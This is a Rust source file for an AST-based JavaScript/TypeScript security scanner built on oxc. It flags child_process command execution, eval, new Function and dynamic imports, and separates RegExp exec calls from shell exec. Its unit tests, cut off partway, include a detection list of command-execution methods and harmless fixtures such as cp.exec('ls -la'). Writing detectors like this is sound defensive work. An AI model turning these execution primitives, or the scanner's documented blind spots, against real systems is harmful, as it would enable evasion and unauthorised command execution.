// AST-based security analysis using oxc
// Provides precise detection of security issues in JavaScript/TypeScript code

use anyhow::{Context, Result};
use oxc_allocator::Allocator;
use oxc_ast::ast::*;
use oxc_ast_visit::walk;
use oxc_ast_visit::Visit;
use oxc_parser::{ParseOptions, Parser, ParserReturn};
use oxc_span::SourceType;
use std::collections::HashMap;
use std::path::Path;

use crate::security::{IssueSeverity, SourceCodeIssue};

/// Module specifiers that resolve to Node's `child_process` module.
const CHILD_PROCESS_MODULES: [&str; 2] = ["child_process", "node:child_process"];

/// `child_process` functions that run a command or a script in a new process.
pub(crate) const COMMAND_METHODS: [&str; 7] = [
    "exec",
    "execSync",
    "execFile",
    "execFileSync",
    "spawn",
    "spawnSync",
    "fork",
];

/// Command methods that are still reported when the receiver cannot be resolved.
///
/// `.exec()` is overwhelmingly `RegExp.prototype.exec()` in real code, so it is
/// only reported once the receiver resolves to `child_process`. `spawn` and
/// `spawnSync` have no common built-in counterpart, so they keep the original
/// behaviour of being reported on any receiver that does not look like a regex.
const UNRESOLVED_REPORTED_METHODS: [&str; 2] = ["spawn", "spawnSync"];

/// Identifiers that behave like CommonJS `require` without being declared.
const REQUIRE_NAMES: [&str; 3] = ["require", "__require", "__non_webpack_require__"];

/// Placeholder method name for a binding taken from `child_process` under a key
/// that cannot be computed statically (`const { [k]: run } = cp`).
const UNKNOWN_METHOD: &str = "*";

/// How many times the binding collector re-walks the program to propagate
/// aliases that are declared after their first use.
const MAX_COLLECTOR_PASSES: usize = 3;

fn is_child_process_specifier(specifier: &str) -> bool {
    CHILD_PROCESS_MODULES.contains(&specifier)
}

/// A module specifier from the AST. `None` means it holds a lone surrogate,
/// which no real module name does.
fn is_child_process_source(specifier: Option<&str>) -> bool {
    specifier.is_some_and(is_child_process_specifier)
}

fn is_command_method(name: &str) -> bool {
    name == UNKNOWN_METHOD || COMMAND_METHODS.contains(&name)
}

/// Tracks the inferred type of a variable for security analysis
#[derive(Debug, Clone, PartialEq)]
enum VarKind {
    /// Variable holds a RegExp value (literal, new RegExp, RegExp.prototype, etc.)
    Regex,
    /// Variable holds a `require`-like function (`createRequire(...)`, an alias of `require`)
    Require,
    /// Variable holds a module loaded with a non-constant specifier (`require(name)`)
    DynamicModule,
    /// Variable holds a function taken from `child_process` (`const { exec } = ...`)
    ChildProcessMethod(String),
    /// Variable holds a child_process module reference
    ChildProcess,
}

impl VarKind {
    /// Bindings only move up this ranking. The table is flat (not scope-aware),
    /// so a name that is bound to `child_process` anywhere in the file stays
    /// dangerous even if the same name is bound to a regex in another scope.
    fn rank(&self) -> u8 {
        match self {
            VarKind::Regex => 1,
            VarKind::Require => 2,
            VarKind::DynamicModule => 3,
            VarKind::ChildProcessMethod(method) if !is_command_method(method) => 4,
            VarKind::ChildProcessMethod(_) => 5,
            VarKind::ChildProcess => 6,
        }
    }
}

/// What an expression evaluates to, as far as the analyzer can tell.
#[derive(Debug, Clone, PartialEq)]
enum Origin {
    Regex,
    Require,
    DynamicModule,
    ChildProcessMethod(String),
    ChildProcess,
    Unknown,
}

impl Origin {
    fn into_kind(self) -> Option<VarKind> {
        match self {
            Origin::Regex => Some(VarKind::Regex),
            Origin::Require => Some(VarKind::Require),
            Origin::DynamicModule => Some(VarKind::DynamicModule),
            Origin::ChildProcessMethod(method) => Some(VarKind::ChildProcessMethod(method)),
            Origin::ChildProcess => Some(VarKind::ChildProcess),
            Origin::Unknown => None,
        }
    }

    /// The value is a module object whose members may be child_process functions.
    fn is_module(&self) -> bool {
        matches!(self, Origin::ChildProcess | Origin::DynamicModule)
    }
}

/// Property accessed by a member expression.
enum PropertyName {
    Static(String),
    /// `obj[expr]` where `expr` is not a constant string
    Dynamic,
    /// `obj.#private`
    Private,
}

/// Evaluate an expression to a constant string, if it is one
/// (`'a'`, `` `a` ``, `'child' + '_process'`).
fn const_string(expr: &Expression<'_>) -> Option<String> {
    match expr.get_inner_expression() {
        // `None` when the string holds a lone surrogate: then it cannot name a
        // module, and treating it as non-constant is the conservative reading.
        Expression::StringLiteral(lit) => lit.value.as_str().map(str::to_string),
        Expression::TemplateLiteral(tpl) => tpl
            .single_quasi()
            .and_then(|s| s.as_str())
            .map(str::to_string),
        Expression::BinaryExpression(bin) if bin.operator == BinaryOperator::Addition => {
            let mut left = const_string(&bin.left)?;
            left.push_str(&const_string(&bin.right)?);
            Some(left)
        }
        _ => None,
    }
}

fn member_property_name(member: &MemberExpression<'_>) -> PropertyName {
    match member {
        MemberExpression::StaticMemberExpression(m) => {
            PropertyName::Static(m.property.name.as_str().to_string())
        }
        MemberExpression::ComputedMemberExpression(m) => match const_string(&m.expression) {
            Some(name) => PropertyName::Static(name),
            None => PropertyName::Dynamic,
        },
        MemberExpression::PrivateFieldExpression(_) => PropertyName::Private,
    }
}

/// Classify an expression as producing a regex value
fn expr_is_regex(expr: &Expression<'_>) -> bool {
    match expr.get_inner_expression() {
        // /pattern/
        Expression::RegExpLiteral(_) => true,

        // new RegExp(...)
        Expression::NewExpression(new_expr) => {
            if let Expression::Identifier(ident) = &new_expr.callee {
                ident.name == "RegExp"
            } else {
                false
            }
        }

        // RegExp(...) call without new
        Expression::CallExpression(call_expr) => {
            if let Expression::Identifier(ident) = &call_expr.callee {
                if ident.name == "RegExp" {
                    return true;
                }
            }
            // Methods like String.prototype.match return regex-like objects
            if let Some(MemberExpression::StaticMemberExpression(static_member)) =
                call_expr.callee.as_member_expression()
            {
                return static_member.property.name == "match";
            }
            false
        }

        // RegExp.prototype or SomethingRegExp.prototype
        expr => {
            if let Some(MemberExpression::StaticMemberExpression(static_member)) =
                expr.as_member_expression()
            {
                if static_member.property.name == "prototype" {
                    if let Expression::Identifier(ident) = &static_member.object {
                        let name_lower = ident.name.to_lowercase();
                        return name_lower.contains("regexp") || name_lower.contains("regex");
                    }
                }
            }
            false
        }
    }
}

/// Name-based heuristic for identifiers the symbol table knows nothing about.
/// Only used for `spawn`/`spawnSync` on unresolved receivers (legacy behaviour).
fn looks_like_regex_name(name: &str) -> bool {
    let name_lower = name.to_lowercase();
    name_lower.contains("regex")
        || name_lower.contains("regexp")
        || name_lower.contains("pattern")
        || name_lower.contains("match")
        || name_lower.ends_with("re")
}

/// Symbol table: variable names mapped to their inferred type.
///
/// The table is flat: it ignores scopes and control flow. That is deliberate.
/// It keeps the analysis cheap on multi-megabyte bundles, and combined with the
/// monotonic ranking in [`VarKind::rank`] it errs towards reporting.
#[derive(Debug, Default)]
struct SymbolTable {
    vars: HashMap<String, VarKind>,
}

impl SymbolTable {
    fn get(&self, name: &str) -> Option<&VarKind> {
        self.vars.get(name)
    }

    /// Record a binding. Returns `true` if the table changed.
    fn bind(&mut self, name: &str, kind: VarKind) -> bool {
        match self.vars.get(name) {
            Some(existing) if existing.rank() >= kind.rank() => false,
            _ => {
                self.vars.insert(name.to_string(), kind);
                true
            }
        }
    }

    /// Infer what an expression evaluates to.
    fn resolve(&self, expr: &Expression<'_>) -> Origin {
        if expr_is_regex(expr) {
            return Origin::Regex;
        }

        match expr.get_inner_expression() {
            Expression::Identifier(ident) => match self.get(ident.name.as_str()) {
                Some(VarKind::Regex) => Origin::Regex,
                Some(VarKind::Require) => Origin::Require,
                Some(VarKind::DynamicModule) => Origin::DynamicModule,
                Some(VarKind::ChildProcessMethod(method)) => {
                    Origin::ChildProcessMethod(method.clone())
                }
                Some(VarKind::ChildProcess) => Origin::ChildProcess,
                None if REQUIRE_NAMES.contains(&ident.name.as_str()) => Origin::Require,
                None => Origin::Unknown,
            },

            Expression::CallExpression(call) => {
                if self.is_create_require(&call.callee) {
                    return Origin::Require;
                }
                self.module_load(call).unwrap_or(Origin::Unknown)
            }

            // `await import('child_process')`
            Expression::AwaitExpression(await_expr) => {
                match await_expr.argument.get_inner_expression() {
                    Expression::ImportExpression(import) => import_origin(import),
                    _ => Origin::Unknown,
                }
            }

            expr => {
                let Some(member) = expr.as_member_expression() else {
                    return Origin::Unknown;
                };
                let object = self.resolve(member.object());
                if !object.is_module() {
                    return Origin::Unknown;
                }
                match member_property_name(member) {
                    // `(await import('child_process')).default` is the module itself
                    PropertyName::Static(name) if name == "default" => object,
                    PropertyName::Static(name) => Origin::ChildProcessMethod(name),
                    PropertyName::Dynamic => Origin::ChildProcessMethod(UNKNOWN_METHOD.into()),
                    PropertyName::Private => Origin::Unknown,
                }
            }
        }
    }

    /// `createRequire(import.meta.url)` / `module.createRequire(...)`
    fn is_create_require(&self, callee: &Expression<'_>) -> bool {
        match callee.get_inner_expression() {
            Expression::Identifier(ident) => ident.name == "createRequire",
            expr => expr
                .as_member_expression()
                .and_then(|m| m.static_property_name())
                .is_some_and(|name| name == "createRequire"),
        }
    }

    /// Whether `callee` loads a CommonJS module.
    fn is_require_callee(&self, callee: &Expression<'_>) -> bool {
        if self.resolve(callee) == Origin::Require {
            return true;
        }
        // module.require(...), process.mainModule.require(...)
        callee
            .get_inner_expression()
            .as_member_expression()
            .and_then(|m| m.static_property_name())
            .is_some_and(|name| name == "require")
    }

    /// If `call` loads a module, classify what it loads:
    /// `Some(ChildProcess)`, `Some(DynamicModule)` for a non-constant specifier,
    /// `None` for any other module or for calls that do not load modules.
    fn module_load(&self, call: &CallExpression<'_>) -> Option<Origin> {
        if !self.is_require_callee(&call.callee) {
            return None;
        }
        let arg = call.arguments.first()?;
        let Some(arg) = arg.as_expression() else {
            // require(...args)
            return Some(Origin::DynamicModule);
        };
        match const_string(arg) {
            Some(specifier) if is_child_process_specifier(&specifier) => Some(Origin::ChildProcess),
            Some(_) => None,
            // Bundler module ids (`__require(42)`) are not dynamic specifiers
            None if matches!(arg.get_inner_expression(), Expression::NumericLiteral(_)) => None,
            None => Some(Origin::DynamicModule),
        }
    }
}

/// Classify a dynamic `import(...)` expression.
fn import_origin(import: &ImportExpression<'_>) -> Origin {
    match const_string(&import.source) {
        Some(specifier) if is_child_process_specifier(&specifier) => Origin::ChildProcess,
        Some(_) => Origin::Unknown,
        None => Origin::DynamicModule,
    }
}

/// First pass: walks the whole program and fills the symbol table, so that
/// the detection pass sees bindings regardless of declaration order
/// (hoisted functions, bundles that define helpers after their use).
#[derive(Debug, Default)]
struct BindingCollector {
    tracked_vars: SymbolTable,
    changed: bool,
    /// The file loads child_process, or a module with a non-constant specifier.
    loads_command_module: bool,
}

impl BindingCollector {
    fn bind(&mut self, name: &str, kind: VarKind) {
        if self.tracked_vars.bind(name, kind) {
            self.changed = true;
        }
    }

    /// Bind every name in `pattern` to the value `origin` it is destructured from.
    fn bind_pattern(&mut self, pattern: &BindingPattern<'_>, origin: Origin) {
        match pattern {
            BindingPattern::BindingIdentifier(ident) => {
                if let Some(kind) = origin.into_kind() {
                    self.bind(ident.name.as_str(), kind);
                }
            }
            BindingPattern::ObjectPattern(obj) if origin.is_module() => {
                for prop in &obj.properties {
                    let method = prop
                        .key
                        .static_name()
                        .and_then(|name| name.as_str().map(str::to_string))
                        .unwrap_or_else(|| UNKNOWN_METHOD.to_string());
                    self.bind_pattern(&prop.value, Origin::ChildProcessMethod(method));
                }
                if let Some(rest) = &obj.rest {
                    self.bind_pattern(&rest.argument, origin);
                }
            }
            // `{ exec = fallback }`
            BindingPattern::AssignmentPattern(assign) => self.bind_pattern(&assign.left, origin),
            _ => {}
        }
    }
}

impl<'a> Visit<'a> for BindingCollector {
    fn visit_variable_declarator(&mut self, decl: &VariableDeclarator<'a>) {
        if let Some(init) = &decl.init {
            let origin = self.tracked_vars.resolve(init);
            self.bind_pattern(&decl.id, origin);
        }
        walk::walk_variable_declarator(self, decl);
    }

    // Track reassignments: x = /pattern/, x = require('child_process'), ...
    fn visit_assignment_expression(&mut self, expr: &AssignmentExpression<'a>) {
        if expr.operator.is_assign() || expr.operator.is_logical() {
            if let AssignmentTarget::AssignmentTargetIdentifier(ident) = &expr.left {
                if let Some(kind) = self.tracked_vars.resolve(&expr.right).into_kind() {
                    self.bind(ident.name.as_str(), kind);
                }
            }
        }
        walk::walk_assignment_expression(self, expr);
    }

    fn visit_call_expression(&mut self, expr: &CallExpression<'a>) {
        if self.tracked_vars.module_load(expr).is_some() {
            self.loads_command_module = true;
        }
        walk::walk_call_expression(self, expr);
    }

    fn visit_import_expression(&mut self, expr: &ImportExpression<'a>) {
        if import_origin(expr).is_module() {
            self.loads_command_module = true;
        }
        walk::walk_import_expression(self, expr);
    }

    fn visit_import_declaration(&mut self, decl: &ImportDeclaration<'a>) {
        if !decl.import_kind.is_type() && is_child_process_source(decl.source.value.as_str()) {
            self.loads_command_module = true;
            for specifier in decl.specifiers.iter().flatten() {
                match specifier {
                    // import { exec } / import { exec as run }
                    ImportDeclarationSpecifier::ImportSpecifier(spec) => {
                        if spec.import_kind.is_type() {
                            continue;
                        }
                        let imported = spec.imported.name();
                        let kind = if imported == "default" {
                            VarKind::ChildProcess
                        } else {
                            VarKind::ChildProcessMethod(imported.as_str().to_string())
                        };
                        self.bind(spec.local.name.as_str(), kind);
                    }
                    // import cp from / import * as cp from
                    ImportDeclarationSpecifier::ImportDefaultSpecifier(spec) => {
                        self.bind(spec.local.name.as_str(), VarKind::ChildProcess);
                    }
                    ImportDeclarationSpecifier::ImportNamespaceSpecifier(spec) => {
                        self.bind(spec.local.name.as_str(), VarKind::ChildProcess);
                    }
                }
            }
        }
        walk::walk_import_declaration(self, decl);
    }

    // TypeScript: import cp = require('child_process')
    fn visit_ts_import_equals_declaration(&mut self, decl: &TSImportEqualsDeclaration<'a>) {
        if let TSModuleReference::ExternalModuleReference(ext) = &decl.module_reference {
            if !decl.import_kind.is_type() && is_child_process_source(ext.expression.value.as_str())
            {
                self.loads_command_module = true;
                self.bind(decl.id.name.as_str(), VarKind::ChildProcess);
            }
        }
        walk::walk_ts_import_equals_declaration(self, decl);
    }
}

/// Security-focused AST visitor
pub struct SecurityVisitor<'a> {
    pub issues: Vec<SourceCodeIssue>,
    pub filepath: String,
    source_text: &'a str,
    /// Symbol table: tracks variable names to their inferred type
    tracked_vars: SymbolTable,
    /// Whether the file loads child_process (or a dynamically named module).
    /// Unresolved `.exec()`-style calls are only surfaced, as `Info`, in such files.
    loads_command_module: bool,
}

impl<'a> SecurityVisitor<'a> {
    pub fn new(filepath: String, source_text: &'a str) -> Self {
        Self {
            issues: Vec::new(),
            filepath,
            source_text,
            tracked_vars: SymbolTable::default(),
            loads_command_module: false,
        }
    }

    /// Analyze a parsed program: collect bindings first, then detect.
    pub fn analyze(&mut self, program: &Program<'a>) {
        let mut collector = BindingCollector::default();
        for _ in 0..MAX_COLLECTOR_PASSES {
            collector.changed = false;
            collector.visit_program(program);
            if !collector.changed {
                break;
            }
        }
        self.tracked_vars = collector.tracked_vars;
        self.loads_command_module = collector.loads_command_module;
        self.visit_program(program);
    }

    fn add_issue(
        &mut self,
        line_number: usize,
        issue_type: String,
        description: String,
        severity: IssueSeverity,
        code_snippet: Option<String>,
    ) {
        self.issues.push(SourceCodeIssue {
            file_path: self.filepath.clone(),
            line_number,
            issue_type,
            description,
            severity,
            code_snippet,
            context: Vec::new(),
        });
    }

    fn get_line_number(&self, offset: u32) -> usize {
        self.source_text[..offset as usize]
            .chars()
            .filter(|&c| c == '\n')
            .count()
            + 1
    }

    fn get_code_snippet(&self, offset: u32, length: u32) -> String {
        let start = offset as usize;
        let end = (offset + length) as usize;
        self.source_text.get(start..end).unwrap_or("").to_string()
    }

    fn report_command_execution(&mut self, span: oxc_span::Span, description: String) {
        let line = self.get_line_number(span.start);
        let snippet = self.get_code_snippet(span.start, span.size());
        self.add_issue(
            line,
            "command_execution".to_string(),
            description,
            IssueSeverity::Critical,
            Some(snippet),
        );
    }

    /// A command-like method on a receiver that could not be resolved.
    ///
    /// Choice: report it as `Info` only in files that load child_process (or a
    /// dynamically named module), and report nothing elsewhere. `Info` findings
    /// carry no weight in the risk score, so this never raises the package
    /// risk level. In files that never load child_process the receiver is
    /// almost always a RegExp (`/re/.exec`, `obj.re.exec`, a parameter), and an
    /// `Info` on every such call would bury real findings in noise. In files
    /// that do load child_process the module may reach the call through a
    /// parameter, an object property or a return value that the flat symbol
    /// table does not follow; the `child_process_import` warning already marks
    /// the file, and the `Info` lines point the reviewer at the candidate calls.
    fn report_unresolved_command(&mut self, span: oxc_span::Span, method: &str) {
        if !self.loads_command_module {
            return;
        }
        let line = self.get_line_number(span.start);
        let snippet = self.get_code_snippet(span.start, span.size());
        self.add_issue(
            line,
            "possible_command_execution".to_string(),
            format!(
                "'{}' called on a value that could not be traced to child_process, in a file that loads child_process",
                method
            ),
            IssueSeverity::Info,
            Some(snippet),
        );
    }

    fn report_child_process_import(&mut self, span: oxc_span::Span) {
        let line = self.get_line_number(span.start);
        let snippet = self.get_code_snippet(span.start, span.size());
        self.add_issue(
            line,
            "child_process_import".to_string(),
            "child_process module imported - can execute system commands".to_string(),
            IssueSeverity::Warning,
            Some(snippet),
        );
    }
}

impl<'a> Visit<'a> for SecurityVisitor<'a> {
    // Detect command execution on child_process (but not RegExp.prototype.exec)
    fn visit_member_expression(&mut self, expr: &MemberExpression<'a>) {
        let span = match expr {
            MemberExpression::ComputedMemberExpression(m) => m.span,
            MemberExpression::StaticMemberExpression(m) => m.span,
            MemberExpression::PrivateFieldExpression(m) => m.span,
        };
        let receiver = self.tracked_vars.resolve(expr.object());

        match (member_property_name(expr), &receiver) {
            (PropertyName::Static(method), Origin::ChildProcess) if is_command_method(&method) => {
                self.report_command_execution(
                    span,
                    format!("Command execution method '{}' detected", method),
                );
            }
            (PropertyName::Dynamic, Origin::ChildProcess) => {
                self.report_command_execution(
                    span,
                    "Dynamic method access on child_process - command execution cannot be ruled out"
                        .to_string(),
                );
            }
            (PropertyName::Static(method), Origin::DynamicModule) if is_command_method(&method) => {
                self.report_command_execution(
                    span,
                    format!(
                        "Command execution method '{}' called on a dynamically required module",
                        method
                    ),
                );
            }
            (PropertyName::Static(_), Origin::Regex) => {}
            (PropertyName::Static(method), _) if is_command_method(&method) => {
                let regex_like_name = matches!(
                    expr.object().get_inner_expression(),
                    Expression::Identifier(ident) if looks_like_regex_name(ident.name.as_str())
                );
                if regex_like_name {
                    // `queryRE.exec(s)`, `pattern.exec(s)`: treated as a regex
                } else if UNRESOLVED_REPORTED_METHODS.contains(&method.as_str()) {
                    self.report_command_execution(
                        span,
                        format!("Command execution method '{}' detected", method),
                    );
                } else {
                    self.report_unresolved_command(span, &method);
                }
            }
            _ => {}
        }

        walk::walk_member_expression(self, expr);
    }

    // Detect uses of functions taken from child_process (`const { exec } = ...`)
    fn visit_identifier_reference(&mut self, ident: &IdentifierReference<'a>) {
        if let Some(VarKind::ChildProcessMethod(method)) =
            self.tracked_vars.get(ident.name.as_str())
        {
            if is_command_method(method) {
                let description = if method == UNKNOWN_METHOD {
                    "Function taken from child_process under a computed name - command execution cannot be ruled out".to_string()
                } else {
                    format!("Command execution method '{}' detected", method)
                };
                self.report_command_execution(ident.span, description);
            }
        }
    }

    // Detect eval() calls and child_process loads
    fn visit_call_expression(&mut self, expr: &CallExpression<'a>) {
        if let Expression::Identifier(ident) = &expr.callee {
            // Check if callee is an identifier named "eval"
            if ident.name == "eval" {
                let line = self.get_line_number(expr.span.start);
                let snippet = self.get_code_snippet(expr.span.start, expr.span.size());

                self.add_issue(
                    line,
                    "eval_usage".to_string(),
                    "Direct eval() usage detected - allows arbitrary code execution".to_string(),
                    IssueSeverity::Critical,
                    Some(snippet),
                );
            }

            // Bare exec(...) whose binding could not be traced to child_process
            if is_command_method(ident.name.as_str())
                && self.tracked_vars.get(&ident.name).is_none()
            {
                let name = ident.name.as_str().to_string();
                self.report_unresolved_command(ident.span, &name);
            }
        }

        if self.tracked_vars.module_load(expr) == Some(Origin::ChildProcess) {
            self.report_child_process_import(expr.span);
        }

        // Continue visiting child nodes
        walk::walk_call_expression(self, expr);
    }

    // Detect dynamic import() calls
    fn visit_import_expression(&mut self, expr: &ImportExpression<'a>) {
        match import_origin(expr) {
            Origin::ChildProcess => self.report_child_process_import(expr.span),
            Origin::DynamicModule => {
                let line = self.get_line_number(expr.span.start);
                let snippet = self.get_code_snippet(expr.span.start, expr.span.size());

                self.add_issue(
                    line,
                    "dynamic_import".to_string(),
                    "Dynamic import with non-literal path - potential security risk".to_string(),
                    IssueSeverity::Warning,
                    Some(snippet),
                );
            }
            _ => {}
        }

        walk::walk_import_expression(self, expr);
    }

    // Static ESM imports of child_process
    fn visit_import_declaration(&mut self, decl: &ImportDeclaration<'a>) {
        if !decl.import_kind.is_type() && is_child_process_source(decl.source.value.as_str()) {
            self.report_child_process_import(decl.span);
        }
        walk::walk_import_declaration(self, decl);
    }

    // Re-exports: export { exec } from 'child_process'
    fn visit_export_from_declaration(&mut self, decl: &ExportFromDeclaration<'a>) {
        if !decl.export_kind.is_type() && is_child_process_source(decl.source.value.as_str()) {
            self.report_child_process_import(decl.span);
        }
        walk::walk_export_from_declaration(self, decl);
    }

    // Re-exports: export * from 'child_process'
    fn visit_export_all_declaration(&mut self, decl: &ExportAllDeclaration<'a>) {
        if !decl.export_kind.is_type() && is_child_process_source(decl.source.value.as_str()) {
            self.report_child_process_import(decl.span);
        }
        walk::walk_export_all_declaration(self, decl);
    }

    // TypeScript: import cp = require('child_process')
    fn visit_ts_import_equals_declaration(&mut self, decl: &TSImportEqualsDeclaration<'a>) {
        if let TSModuleReference::ExternalModuleReference(ext) = &decl.module_reference {
            if !decl.import_kind.is_type() && is_child_process_source(ext.expression.value.as_str())
            {
                self.report_child_process_import(decl.span);
            }
        }
        walk::walk_ts_import_equals_declaration(self, decl);
    }

    // Detect new Function() calls
    fn visit_new_expression(&mut self, expr: &NewExpression<'a>) {
        if let Expression::Identifier(ident) = &expr.callee {
            if ident.name == "Function" {
                let line = self.get_line_number(expr.span.start);
                let snippet = self.get_code_snippet(expr.span.start, expr.span.size());

                self.add_issue(
                    line,
                    "dynamic_function".to_string(),
                    "Dynamic function creation with new Function() - potential code injection"
                        .to_string(),
                    IssueSeverity::Warning,
                    Some(snippet),
                );
            }
        }

        walk::walk_new_expression(self, expr);
    }
}

/// How much of a file `oxc` understood.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ParseStatus {
    /// No syntax errors: the AST findings cover the whole file.
    Clean,
    /// The parser reported syntax errors but recovered and returned a tree.
    ///
    /// The tree can be missing code: an invalid character at the top level, for
    /// example, ends the program there without the parser giving up, so the rest
    /// of the file is absent from the AST.
    Recovered(ParseError),
    /// The parser gave up. The program is empty, so there are no AST findings.
    Failed(ParseError),
}

/// The first syntax error of a file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParseError {
    pub message: String,
    /// 1-based line of the error, or 1 when oxc gives no location.
    pub line_number: usize,
    /// Total number of syntax errors reported.
    pub error_count: usize,
}

/// AST findings for one file, together with how well it parsed.
#[derive(Debug, Clone)]
pub struct AstAnalysis {
    pub issues: Vec<SourceCodeIssue>,
    pub parse: ParseStatus,
}

/// Analyze JavaScript/TypeScript file for security issues using AST.
///
/// Returns an error when the file cannot be read or `oxc` cannot parse it at
/// all. Callers that must analyse every file should use [`analyze_source`],
/// which also says how well the file parsed.
pub fn analyze_js_file(path: &Path) -> Result<Vec<SourceCodeIssue>> {
    let source_text = read_source(path)?;
    analyze_js_source(&source_text, path.to_string_lossy().to_string())
}

/// Read a source file the way Node does: invalid UTF-8 is replaced, not refused.
///
/// A single invalid byte (in a comment, say) must not exempt a file from the
/// analysis, because Node still runs it.
pub fn read_source(path: &Path) -> Result<String> {
    let bytes =
        std::fs::read(path).with_context(|| format!("Failed to read file: {}", path.display()))?;
    Ok(match String::from_utf8(bytes) {
        Ok(text) => text,
        Err(err) => String::from_utf8_lossy(err.as_bytes()).into_owned(),
    })
}

/// Analyze JavaScript/TypeScript source code for security issues.
///
/// Returns the AST findings, or an error when `oxc` cannot parse the source at
/// all (see [`ParseStatus::Failed`]). Findings of a recovered parse are
/// returned as they are.
pub fn analyze_js_source(source_text: &str, filepath: String) -> Result<Vec<SourceCodeIssue>> {
    let analysis = analyze_source(source_text, filepath);
    match analysis.parse {
        ParseStatus::Failed(err) => {
            Err(anyhow::anyhow!("line {}: {}", err.line_number, err.message))
        }
        _ => Ok(analysis.issues),
    }
}

/// Analyze source code and report how well it parsed.
///
/// A recovered program is still analysed: whatever the parser kept is real
/// code, and dropping it would lose findings. The caller decides how to cover
/// what the parser may have skipped.
pub fn analyze_source(source_text: &str, filepath: String) -> AstAnalysis {
    let allocator = Allocator::default();

    // Determine source type from filepath
    let source_type = if filepath.ends_with(".ts") || filepath.ends_with(".tsx") {
        SourceType::ts()
    } else if filepath.ends_with(".jsx") {
        SourceType::jsx()
    } else if filepath.ends_with(".mjs") {
        SourceType::mjs()
    } else if filepath.ends_with(".cjs") {
        SourceType::cjs()
    } else {
        SourceType::unambiguous()
    };

    // Node wraps CommonJS modules in a function, so a top-level `return` is
    // valid there. Accepting it keeps such files out of the recovered path.
    let options = ParseOptions {
        allow_return_outside_function: true,
        ..ParseOptions::default()
    };

    let ParserReturn {
        program,
        diagnostics,
        fatal_error,
        ..
    } = Parser::new(&allocator, source_text, source_type)
        .with_options(options)
        .parse();

    let first_error = diagnostics.errors().next().map(|err| {
        let offset = err
            .labels
            .as_slice()
            .first()
            .map(|label| label.offset() as usize)
            .unwrap_or(0);
        ParseError {
            message: err.message.to_string(),
            line_number: line_of_offset(source_text, offset),
            error_count: diagnostics.errors().count(),
        }
    });

    let parse = match first_error {
        None => ParseStatus::Clean,
        Some(err) if fatal_error => ParseStatus::Failed(err),
        Some(err) => ParseStatus::Recovered(err),
    };

    let mut visitor = SecurityVisitor::new(filepath, source_text);
    if !fatal_error {
        visitor.analyze(&program);
    }

    AstAnalysis {
        issues: visitor.issues,
        parse,
    }
}

/// 1-based line of a byte offset (clamped to the source).
fn line_of_offset(source_text: &str, offset: usize) -> usize {
    let end = offset.min(source_text.len());
    source_text.as_bytes()[..end]
        .iter()
        .filter(|&&b| b == b'\n')
        .count()
        + 1
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_detect_eval() {
        let code = r#"
            const x = eval("1 + 1");
            console.log(x);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(issues.iter().any(|i| i.issue_type == "eval_usage"));
    }

    #[test]
    fn test_detect_new_function() {
        let code = r#"
            const fn = new Function('return 1');
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(issues.iter().any(|i| i.issue_type == "dynamic_function"));
    }

    #[test]
    fn test_ignore_eval_in_string() {
        let code = r#"
            console.log("eval() is dangerous");
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(!issues.iter().any(|i| i.issue_type == "eval_usage"));
    }

    #[test]
    fn test_detect_child_process() {
        let code = r#"
            const cp = require('child_process');
            cp.exec('ls');
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(issues
            .iter()
            .any(|i| i.issue_type == "child_process_import"));
        assert!(issues.iter().any(|i| i.issue_type == "command_execution"));
    }

    #[test]
    fn test_dynamic_import() {
        let code = r#"
            const moduleName = "dangerous";
            import(moduleName);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(issues.iter().any(|i| i.issue_type == "dynamic_import"));
    }

    #[test]
    fn test_static_import_safe() {
        let code = r#"
            import("./safe-module");
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(!issues.iter().any(|i| i.issue_type == "dynamic_import"));
    }

    #[test]
    fn test_regex_exec_safe() {
        let code = r#"
            const match = /^\/(.*)\/([yugi]*)$/.exec(value);
            const pattern = /test/;
            pattern.exec(str);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(!issues.iter().any(|i| i.issue_type == "command_execution"));
    }

    #[test]
    fn test_child_process_exec_dangerous() {
        let code = r#"
            const cp = require('child_process');
            cp.exec('ls -la');
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(issues.iter().any(|i| i.issue_type == "command_execution"));
    }

    #[test]
    fn test_new_regexp_exec_safe() {
        let code = r#"
            const regex = new RegExp('pattern');
            regex.exec(str);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(!issues.iter().any(|i| i.issue_type == "command_execution"));
    }

    #[test]
    fn test_named_regexp_variable_safe() {
        let code = r#"
            var simpleEncodingRegExp = /^\s*([^\s;]+)\s*(?:;(.*))?$/;
            var match = simpleEncodingRegExp.exec(str);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "simpleEncodingRegExp.exec() should not be flagged as command execution"
        );
    }

    #[test]
    fn test_various_regex_names_safe() {
        let code = r#"
            const myPattern = /test/;
            const urlMatch = /url/;
            const testRe = /re/;
            
            myPattern.exec(str);
            urlMatch.exec(str);
            testRe.exec(str);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Variables with regex-related names should not be flagged"
        );
    }

    #[test]
    fn test_regexp_prototype_variable_safe() {
        // Babel case: var e = RegExp.prototype; e.exec.call(...)
        let code = r#"
            function test() {
                var e = RegExp.prototype;
                var result = e.exec.call(this, str);
                return result;
            }
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "RegExp.prototype variable should not be flagged as command execution"
        );
    }

    #[test]
    fn test_babel_regexp_wrapper_safe() {
        // Real Babel wrapRegExp helper case
        let code = r#"
            function _wrapRegExp() {
                var e = RegExp.prototype;
                function BabelRegExp(e, t, p) {
                    var o = RegExp(e, t);
                    return o;
                }
